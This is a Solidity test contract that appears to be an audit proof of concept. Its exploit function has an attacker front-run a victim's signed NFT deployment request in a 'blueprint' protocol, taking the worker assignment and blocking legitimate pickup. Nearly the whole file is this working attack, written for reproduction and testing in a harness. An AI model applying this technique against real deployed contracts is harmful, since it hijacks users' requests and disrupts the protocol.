// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_509_L08_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private constant RELAYER = address(0xBEEF);
    address private constant WORKER2 = address(0xB0B);
    address private constant ATTACKER = address(0xBAD);

    MockERC721 private nft;
    address private victim;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        victim = vm.addr(PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes32 pidA = bytes32(uint256(0x1111));
        bytes32 pidB = bytes32(uint256(0x2222));
        bytes32 reqA = _signedNftRequest(pidA, 1);
        bytes32 reqB = _signedNftRequest(pidB, 2);

        vm.prank(WORKER2);
        bool okBefore = _probe(
            "worker_pickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "baseline pickup failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        vm.prank(WORKER2);
        bool okAfter = _probe(
            "worker_pickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "attacker did not block fresh pickup");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assignedWorker, ATTACKER, "attacker not assigned");
    }

    function _signedNftRequest(bytes32 pid, uint256 tokenId) private returns (bytes32) {
        string memory prop = "proposal";
        string memory url = "server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(RELAYER);
        return blueprint.createAgentWithSigWithNFT(pid, prop, address(0), url, sig, tokenId);
    }
}
